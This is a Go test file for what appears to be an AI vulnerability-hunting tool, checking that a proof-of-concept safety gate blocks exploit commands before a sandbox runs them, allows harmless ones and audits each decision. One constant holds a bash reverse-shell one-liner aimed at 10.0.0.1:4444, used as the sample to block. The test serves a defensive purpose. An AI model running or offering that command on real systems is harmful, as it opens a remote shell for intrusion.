package dispatch

import (
	"context"
	"errors"
	"path/filepath"
	"testing"
	"time"

	"AIxVuln/dispatch/runtime"
	"AIxVuln/reflex"
	"AIxVuln/safety"
)

type pocRecordingAuditor struct {
	entries []safety.Entry
}

func (a *pocRecordingAuditor) Record(_ context.Context, e safety.Entry) error {
	a.entries = append(a.entries, e)
	return nil
}

const pocWiringExploitCommand = "bash -i >& /dev/tcp/10.0.0.1/4444 0>&1"

// TestComposeV3POCSafetyFilter pins that the POC filter flag composes a gate
// with an auditor and Apply carries the mode onto the lane config.
func TestComposeV3POCSafetyFilter(t *testing.T) {
	resetV3Config(t)
	setV3Config(t, "poc_safety_filter", "true")
	setV3Config(t, "engagement_mode", "validation")

	components, err := ComposeV3(LoadV3Settings(), V3Deps{DataDir: t.TempDir()})
	if err != nil {
		t.Fatalf("ComposeV3: %v", err)
	}
	if components == nil {
		t.Fatal("ComposeV3 returned nil with poc_safety_filter enabled")
	}
	t.Cleanup(func() { _ = components.Close() })
	if components.POCGate == nil {
		t.Fatal("POCGate is nil, want a composed gate")
	}
	if components.Auditor == nil {
		t.Fatal("Auditor is nil, want POC decisions auditable")
	}

	var opts LaneOptions
	components.Apply(&opts)
	if opts.Config.POCGate != components.POCGate {
		t.Fatal("Apply did not carry POCGate onto Config")
	}
	if opts.Config.POCMode != "validation" {
		t.Fatalf("POCMode = %q, want validation", opts.Config.POCMode)
	}
}

// TestStartLanePOCGateBlocksExploitCommand pins that the explore runtime
// refuses an exploit-capable command before it reaches the sandbox while an
// ordinary validation command still runs, and every decision is audited.
func TestStartLanePOCGateBlocksExploitCommand(t *testing.T) {
	auditor := &pocRecordingAuditor{}
	cfg := laneTestConfig()
	cfg.POCGate = &safety.POCGate{Auditor: auditor}
	cfg.POCMode = "validation"
	inner := &countingRuntime{}
	d, err := StartLane(context.Background(), LaneOptions{
		Config:      cfg,
		GraphDBPath: filepath.Join(t.TempDir(), "graph.db"),
		Runtime:     inner,
		Complete:    fakeComplete,
	})
	if err != nil {
		t.Fatalf("StartLane: %v", err)
	}
	defer d.Close()

	exec := d.currentExecutor()
	if exec == nil {
		t.Fatal("lane has no executor")
	}
	if _, err := exec.rt.Exec(context.Background(), "p1", runtime.ExecRequest{Command: pocWiringExploitCommand}); !errors.Is(err, safety.ErrPOCBlocked) {
		t.Fatalf("exploit command error = %v, want ErrPOCBlocked", err)
	}
	if inner.calls != 0 {
		t.Fatalf("sandbox calls after blocked POC = %d, want 0", inner.calls)
	}
	if _, err := exec.rt.Exec(context.Background(), "p1", runtime.ExecRequest{Command: "echo ok"}); err != nil {
		t.Fatalf("validation command error = %v, want nil", err)
	}
	if inner.calls != 1 {
		t.Fatalf("sandbox calls after allowed POC = %d, want 1", inner.calls)
	}
	if len(auditor.entries) != 2 {
		t.Fatalf("audit entries = %d, want 2: %+v", len(auditor.entries), auditor.entries)
	}
	if auditor.entries[0].Outcome != "poc_blocked" || auditor.entries[1].Outcome != "poc_allowed" {
		t.Fatalf("audit outcomes = %q, %q; want poc_blocked, poc_allowed", auditor.entries[0].Outcome, auditor.entries[1].Outcome)
	}
}

// TestStartLanePOCGateGuardsReflexExec pins that the same POC filter runs
// before the reflex runtime's exec primitive.
func TestStartLanePOCGateGuardsReflexExec(t *testing.T) {
	var innerCalls int
	runner := &ReflexRunner{
		Runtime: &reflex.Runtime{
			DefaultTimeout: time.Second,
			Exec: func(context.Context, string, string, string, time.Duration) (string, string, int, error) {
				innerCalls++
				return "ok", "", 0, nil
			},
		},
	}
	cfg := laneTestConfig()
	cfg.POCGate = &safety.POCGate{Auditor: &pocRecordingAuditor{}}
	cfg.POCMode = "validation"
	d, err := StartLane(context.Background(), LaneOptions{
		Config:      cfg,
		GraphDBPath: filepath.Join(t.TempDir(), "graph.db"),
		Complete:    fakeComplete,
		Reflex:      runner,
	})
	if err != nil {
		t.Fatalf("StartLane: %v", err)
	}
	defer d.Close()

	reflexRT := d.currentExecutor().reflex.Runtime
	if _, _, _, err := reflexRT.Exec(context.Background(), "p1", pocWiringExploitCommand, "/", time.Second); !errors.Is(err, safety.ErrPOCBlocked) {
		t.Fatalf("reflex exploit exec error = %v, want ErrPOCBlocked", err)
	}
	if innerCalls != 0 {
		t.Fatalf("inner reflex exec calls after blocked POC = %d, want 0", innerCalls)
	}
	if _, _, _, err := reflexRT.Exec(context.Background(), "p1", "echo ok", "/", time.Second); err != nil {
		t.Fatalf("reflex validation exec error = %v, want nil", err)
	}
	if innerCalls != 1 {
		t.Fatalf("inner reflex exec calls after allowed POC = %d, want 1", innerCalls)
	}
}
